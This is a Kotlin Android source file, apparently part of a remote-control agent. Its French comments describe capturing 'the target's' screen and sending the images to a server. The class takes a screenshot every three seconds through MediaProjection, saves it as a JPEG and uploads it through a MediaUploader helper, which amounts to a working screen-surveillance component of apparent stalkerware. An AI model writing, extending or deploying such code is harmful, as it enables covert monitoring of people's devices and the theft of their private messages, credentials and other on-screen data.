package com.remotecontrol.agent.core

import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Handler
import android.os.Looper
import android.util.Log
import java.io.File
import java.io.FileOutputStream
import java.text.SimpleDateFormat
import java.util.*

/**
 * Capture l'écran de la cible et envoie des images au serveur.
 * Utilise MediaProjection + ImageReader pour capturer des frames.
 */
class ScreenCaptureManager(private val context: Context) {

    companion object {
        private const val TAG = "ScreenCaptureManager"
        private const val CAPTURE_INTERVAL_MS = 3000L // 3 secondes entre captures
    }

    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private var isCapturing = false
    private val handler = Handler(Looper.getMainLooper())

    /**
     * Démarre la capture d'écran avec le resultCode et dataIntent de MediaProjection.
     */
    fun start(resultCode: Int, data: Intent) {
        if (isCapturing) return

        try {
            val mpm = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            mediaProjection = mpm.getMediaProjection(resultCode, data)

            // Configuration de l'ImageReader
            val metrics = context.resources.displayMetrics
            val width = metrics.widthPixels
            val height = metrics.heightPixels
            val density = metrics.densityDpi

            imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)

            // VirtualDisplay pour capturer l'écran
            virtualDisplay = mediaProjection?.createVirtualDisplay(
                "ScreenCapture",
                width, height, density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReader?.surface, null, null
            )

            isCapturing = true
            captureLoop()

            Log.d(TAG, "✅ Capture d'écran démarrée ($width x $height)")
        } catch (e: Exception) {
            Log.e(TAG, "Erreur démarrage capture", e)
        }
    }

    private fun captureLoop() {
        if (!isCapturing) return

        captureScreenshot()

        // Replanifie la prochaine capture
        handler.postDelayed({ captureLoop() }, CAPTURE_INTERVAL_MS)
    }

    private fun captureScreenshot() {
        try {
            val image = imageReader?.acquireLatestImage() ?: return

            val plane = image.planes[0]
            val buffer = plane.buffer
            val pixelStride = plane.pixelStride
            val rowStride = plane.rowStride
            val rowPadding = rowStride - pixelStride * image.width

            // Créer le bitmap
            val bitmap = Bitmap.createBitmap(
                image.width + rowPadding / pixelStride,
                image.height,
                Bitmap.Config.ARGB_8888
            )
            bitmap.copyPixelsFromBuffer(buffer)
            image.close()

            // Sauvegarder en JPEG
            val file = File(
                context.getExternalFilesDir(null),
                "screen_${SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(Date())}.jpg"
            )

            FileOutputStream(file).use { out ->
                bitmap.compress(Bitmap.CompressFormat.JPEG, 70, out)
                out.flush()
            }

            // Envoyer au serveur
            MediaUploader.upload(context, file, "screen")

            Log.d(TAG, "📸 Capture envoyée: ${file.name}")

        } catch (e: Exception) {
            Log.e(TAG, "Erreur capture screenshot", e)
        }
    }

    fun stop() {
        isCapturing = false
        handler.removeCallbacksAndMessages(null)
        virtualDisplay?.release()
        imageReader?.close()
        mediaProjection?.stop()
        virtualDisplay = null
        imageReader = null
        mediaProjection = null
        Log.d(TAG, "Capture d'écran arrêtée")
    }
}